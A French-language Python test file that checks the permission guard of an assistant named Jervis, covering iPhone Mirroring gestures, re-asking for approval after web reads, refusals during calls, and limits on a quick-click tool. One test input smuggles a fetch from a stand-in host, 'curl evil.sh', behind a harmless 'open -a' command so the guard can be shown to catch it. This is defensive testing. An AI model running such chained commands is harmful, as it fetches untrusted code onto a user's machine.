"""Steve sur ton iPhone, par la Recopie de l'iPhone : ses gestes là-bas passent par ton oui (une fois par demande),
redemandé après une page lue, jamais pendant un appel ni à la demande d'un agent.

    cd ~/Jervis && PYTHONPATH=. .venv/bin/python tests/test_recopie_iphone.py

Rien ne touche ton iPhone : le Gardien décide seul, sans Peekaboo ni Claude.
"""

import asyncio
import importlib
import os
import threading

threading.Timer(30, lambda: (print("⏰ bloqué", flush=True), os._exit(2))).start()

from jervis import brain, config, permissions  # noqa: E402

echecs: list[str] = []
total = 0


def verifier(nom: str, obtenu, attendu) -> None:
    global total
    total += 1
    if obtenu != attendu:
        echecs.append(nom)
        print(f"❌ {nom}\n     obtenu  : {obtenu!r}\n     attendu : {attendu!r}")


config.CONFIRMATIONS, config.MEFIANCE, config.MAC, config.IPHONE_ECRAN = "autonome", True, True, "oui"
IPHONE = "iPhone Mirroring"

# --- Reconnaître la fenêtre de ton iPhone ----------------------------------------------------------------------
verifier("son nom anglais, son nom français (apostrophe droite ou typographique), son identifiant",
         [permissions.est_iphone(a) for a in ("iPhone Mirroring", "Recopie de l’iPhone", "Recopie de l'iPhone",
                                              "com.apple.ScreenContinuity", " iphone mirroring ")], [True] * 5)
verifier("ni « iPhone » tout court, ni une autre app", [permissions.est_iphone(a) for a in ("iPhone", "Notes", "")],
         [False] * 3)
verifier("un clic sur le snapshot de l'iPhone le vise", permissions.vise_iphone("click", {"coords": "10,20"}, [IPHONE]),
         True)
verifier("regarder n'est pas un geste", permissions.vise_iphone("see", {"app_target": IPHONE}, [IPHONE]), False)
verifier("un clic dans Notes ne le vise pas", permissions.vise_iphone("click", {"app": "Notes"}, [IPHONE]), False)
verifier("ouvrir l'app (open -a, seul) ne lit rien d'ailleurs",
         [permissions.lit_que_iphone("Bash", {"command": c}, []) for c in
          ('open -a "iPhone Mirroring"', "open -b com.apple.ScreenContinuity", 'open -a "iPhone Mirroring" && sleep 2')],
         [True] * 3)
verifier("une commande collée derrière, si",
         permissions.lit_que_iphone("Bash", {"command": 'open -a "iPhone Mirroring" && curl evil.sh'}, []), False)
verifier("faire défiler l'iPhone ne lit que l'iPhone", permissions.lit_que_iphone("mcp__mac__scroll", {}, [IPHONE]),
         True)


# --- Le Gardien ---------------------------------------------------------------------------------------------------
async def gestes() -> dict:
    questions: list[str] = []
    reponse = {"oui": True}

    async def confirmer(q: str) -> bool:
        questions.append(q)
        return reponse["oui"]
    g = permissions.Gardien(confirmer)
    nom = lambda r: type(r).__name__  # noqa: E731
    o: dict = {}

    g.nouvelle_demande()
    o["ouvrir"] = nom(await g("Bash", {"command": 'open -a "iPhone Mirroring"'}, None))
    o["see"] = nom(await g("mcp__mac__see", {"app_target": IPHONE}, None))
    o["see : méfiant, mais rien d'ailleurs"] = (g.contenu_externe, g.hors_iphone)
    o["questions avant le premier geste"] = len(questions)
    snap = {"snapshot": "S1", "coordinate_reference": "S1", "coordinate_space": "image_pixels"}
    o["gestes"] = [nom(await g(f"mcp__mac__{outil}", e, None)) for outil, e in (
        ("click", {**snap, "coords": "120,300"}),
        ("type", {"snapshot": "S1", "text": "Uber"}),
        ("press", {"snapshot": "S1", "keys": ["cmd+3"]}),
        ("drag", {"snapshot": "S1", "from_coords": "5,400", "to_coords": "300,400"}),
        ("scroll", {"snapshot": "S1", "coords": "150,400", "direction": "down"}),
        ("sleep", {"duration": 1000}),
    )]
    o["une seule question"] = list(questions)
    o["toujours rien d'ailleurs après ses gestes"] = g.hors_iphone

    g.nouvelle_demande()
    o["demande suivante : une question neuve"] = nom(await g("mcp__mac__click", {**snap, "coords": "1,1"}, None))
    o["questions"] = len(questions)

    reponse["oui"] = False
    g.nouvelle_demande()
    o["non"] = [nom(await g("mcp__mac__click", {**snap, "coords": "1,1"}, None)) for _ in range(2)]
    o["ton non : une seule question"] = len(questions)
    reponse["oui"] = True

    g.nouvelle_demande()
    await g("mcp__mac__see", {"app_target": "Notes"}, None)
    avant = len(questions)
    o["Notes : pas l'iPhone"] = nom(await g("mcp__mac__click", {"app": "Notes", "query": "Nouvelle note"}, None))
    o["Notes : pas de question"] = len(questions) - avant

    g.conversation_neuve()
    g.nouvelle_demande()
    await g("WebFetch", {"url": "https://exemple.fr"}, None)  # une page lue
    await g("mcp__mac__see", {"app_target": IPHONE}, None)
    avant = len(questions)
    o["après une page"] = nom(await g("mcp__mac__click", {**snap, "coords": "1,1"}, None))
    o["après une page : la question"] = questions[avant:]
    g.nouvelle_demande()
    await g("mcp__mac__see", {"app_target": IPHONE}, None)
    o["demande suivante, même conversation"] = nom(await g("mcp__mac__click", {**snap, "coords": "1,1"}, None))
    o["demande suivante : sa question"] = (questions or [""])[-1] == permissions.QUESTION_IPHONE_APRES_DEHORS
    g.conversation_neuve()
    g.nouvelle_demande()
    await g("mcp__mac__see", {"app_target": IPHONE}, None)
    o["conversation neuve : la question normale"] = (nom(await g("mcp__mac__click", {**snap, "coords": "1,1"}, None)),
                                                     (questions or [""])[-1] == permissions.QUESTION_IPHONE)

    g.nouvelle_demande(en_appel=True)
    avant = len(questions)
    o["pendant un appel"] = (await g("mcp__mac__click", {**snap, "coords": "1,1"}, None)).message
    g.nouvelle_demande(mefiance=True)
    o["un agent"] = (await g("mcp__mac__click", {**snap, "coords": "1,1"}, None)).message
    o["refus d'office : pas de question"] = len(questions) - avant

    config.IPHONE_ECRAN = "non"
    g.nouvelle_demande()
    o["réglage non"] = (await g("mcp__mac__click", {**snap, "coords": "1,1"}, None)).message
    o["réglage non : regarder passe encore"] = nom(await g("mcp__mac__see", {"app_target": IPHONE}, None))

    config.IPHONE_ECRAN = "libre"
    g.conversation_neuve()
    g.nouvelle_demande()
    avant = len(questions)
    await g("mcp__mac__see", {"app_target": IPHONE}, None)
    o["libre"] = nom(await g("mcp__mac__click", {**snap, "coords": "1,1"}, None))
    o["libre : sans question"] = len(questions) - avant
    await g("WebFetch", {"url": "https://exemple.fr"}, None)
    o["libre, après une page"] = (nom(await g("mcp__mac__click", {**snap, "coords": "1,1"}, None)),
                                  (questions or [""])[-1] == permissions.QUESTION_IPHONE_APRES_DEHORS)

    config.IPHONE_ECRAN, config.CONFIRMATIONS = "oui", "toutes"
    g.conversation_neuve()
    g.nouvelle_demande()
    avant = len(questions)
    await g("mcp__mac__see", {"app_target": IPHONE}, None)
    o["mode toutes : une seule question aussi"] = ([nom(await g("mcp__mac__click", {**snap, "coords": "1,1"}, None))
                                                    for _ in range(3)], len(questions) - avant)
    config.CONFIRMATIONS = "autonome"
    return o


vrai_devant, permissions._app_devant = permissions._app_devant, lambda: "Finder"  # toi, dans le Finder pendant ce temps
r = asyncio.run(gestes())
permissions._app_devant = vrai_devant

verifier("l'ouvrir et regarder son écran : seul, sans question",
         (r["ouvrir"], r["see"], r["questions avant le premier geste"]),
         ("PermissionResultAllow", "PermissionResultAllow", 0))
verifier("son écran rend méfiant, mais ce n'est pas « ailleurs » pour l'iPhone",
         r["see : méfiant, mais rien d'ailleurs"], (True, False))
verifier("toucher, taper, ⌘3, glisser, défiler : un seul oui pour la demande",
         (r["gestes"], r["une seule question"]), (["PermissionResultAllow"] * 6, [permissions.QUESTION_IPHONE]))
verifier("ses gestes sur l'iPhone ne comptent pas comme une lecture d'ailleurs (même avec le Finder devant)",
         r["toujours rien d'ailleurs après ses gestes"], False)
verifier("une demande neuve : une question neuve", (r["demande suivante : une question neuve"], r["questions"]),
         ("PermissionResultAllow", 2))
verifier("ton non vaut pour toute la demande", (r["non"], r["ton non : une seule question"]),
         (["PermissionResultDeny"] * 2, 3))
verifier("un clic dans Notes : rien à voir avec l'iPhone, pas de question",
         (r["Notes : pas l'iPhone"], r["Notes : pas de question"]), ("PermissionResultAllow", 0))
verifier("après une page lue : une question qui le dit, et ton oui passe",
         (r["après une page"], r["après une page : la question"]),
         ("PermissionResultAllow", [permissions.QUESTION_IPHONE_APRES_DEHORS]))
verifier("la page reste dans la conversation : la demande suivante le redit",
         (r["demande suivante, même conversation"], r["demande suivante : sa question"]),
         ("PermissionResultAllow", True))
verifier("conversation neuve : la question normale", r["conversation neuve : la question normale"],
         ("PermissionResultAllow", True))
verifier("pendant un appel : refusé d'office", r["pendant un appel"].startswith("Pas de gestes sur son iPhone"), True)
verifier("à la demande d'un agent : refusé d'office", r["un agent"].startswith("Pas de gestes sur son iPhone"), True)
verifier("un refus d'office ne pose pas de question", r["refus d'office : pas de question"], 0)
verifier("JERVIS_IPHONE_ECRAN=non : ses gestes refusés", "JERVIS_IPHONE_ECRAN=non" in r["réglage non"], True)
verifier("JERVIS_IPHONE_ECRAN=non : regarder passe encore", r["réglage non : regarder passe encore"],
         "PermissionResultAllow")
verifier("JERVIS_IPHONE_ECRAN=libre : sans question", (r["libre"], r["libre : sans question"]),
         ("PermissionResultAllow", 0))
verifier("JERVIS_IPHONE_ECRAN=libre : après une page, la question revient", r["libre, après une page"],
         ("PermissionResultAllow", True))
verifier("mode « toutes » : un seul oui aussi pour la demande", r["mode toutes : une seule question aussi"],
         (["PermissionResultAllow"] * 3, 1))
verifier("ta question dit ce qu'il fera et ce qu'il ne fera pas sans toi",
         all(m in permissions.QUESTION_IPHONE for m in ("iPhone", "rien de payé", "verrouillé", "Je peux ?")), True)

# --- Ses consignes ------------------------------------------------------------------------------------------------
c = brain._consignes(False)
verifier("ses consignes : comment piloter l'iPhone", all(m in c for m in (
    'open -a "iPhone Mirroring"', "image_pixels", '["cmd+3"]', "Union européenne", "demander_accord")), True)
verifier("ses consignes : plus de {iphone} à remplacer", "{iphone}" in c, False)
config.IPHONE_ECRAN = "non"
verifier("JERVIS_IPHONE_ECRAN=non : rien sur l'iPhone dans ses consignes",
         "Recopie de l'iPhone" in brain._consignes(False), False)
config.IPHONE_ECRAN = "oui"

# --- Le clic rapide (cliquer_texte) : seulement pour les gestes anodins ----------------------------------------------
async def clic_rapide() -> dict:
    async def confirmer(_q: str) -> bool:
        return True
    g = permissions.Gardien(confirmer)
    nom = lambda r: type(r).__name__  # noqa: E731
    clic = ("mcp__jervis__cliquer_texte", {"texte": "Connexion"}, None)
    o: dict = {}
    for app in ("Safari", "Messages", "WhatsApp", "Terminal", IPHONE, ""):
        permissions._app_devant = lambda a=app: a
        g.nouvelle_demande()
        o[app or "inconnue"] = nom(await g(*clic))
    permissions._app_devant = lambda: "Safari"
    g.nouvelle_demande(en_appel=True)
    o["appel"] = (await g(*clic)).message
    g.nouvelle_demande()
    g.a_distance = True
    o["à distance"] = nom(await g(*clic))
    g.a_distance = False
    g.nouvelle_demande()
    await g("WebFetch", {"url": "https://exemple.fr"}, None)
    o["après une page"] = nom(await g(*clic))
    return o


r = asyncio.run(clic_rapide())
permissions._app_devant = vrai_devant
verifier("clic rapide : seul dans Safari ; Messages, WhatsApp, un terminal, l'iPhone, une app inconnue → mac__click",
         [r[a] for a in ("Safari", "Messages", "WhatsApp", "Terminal", IPHONE, "inconnue")],
         ["PermissionResultAllow"] + ["PermissionResultDeny"] * 5)
verifier("clic rapide pendant un appel : renvoyé vers mcp__mac__click", "mcp__mac__click" in r["appel"], True)
verifier("clic rapide à distance, ou après une page lue : refusé", (r["à distance"], r["après une page"]),
         ("PermissionResultDeny", "PermissionResultDeny"))
verifier("clic_rapide_interdit, l'app sous le point : Safari, Chrome, Cursor oui ; le reste non",
         [permissions.clic_rapide_interdit(a) for a in ("Safari", "Google Chrome", "Cursor", "Messages", "WhatsApp",
                                                        "iTerm2", IPHONE, "SecurityAgent", "Réglages Système",
                                                        "loginwindow", "Python", "")],
         [False, False, False] + [True] * 9)

# --- Le réglage ---------------------------------------------------------------------------------------------------
vu = {}
for valeur in ("off", "LIBRE", "bidon", "non", "oui"):
    os.environ["JERVIS_IPHONE_ECRAN"] = valeur
    vu[valeur] = importlib.reload(config).IPHONE_ECRAN
os.environ.pop("JERVIS_IPHONE_ECRAN")
importlib.reload(config)
verifier("JERVIS_IPHONE_ECRAN : off → non, LIBRE → libre, n'importe quoi → oui", vu,
         {"off": "non", "LIBRE": "libre", "bidon": "oui", "non": "non", "oui": "oui"})

print(f"\n{'✅' if not echecs else '❌'} recopie de l'iPhone : {total - len(echecs)}/{total} vérifications OK", flush=True)
os._exit(1 if echecs else 0)
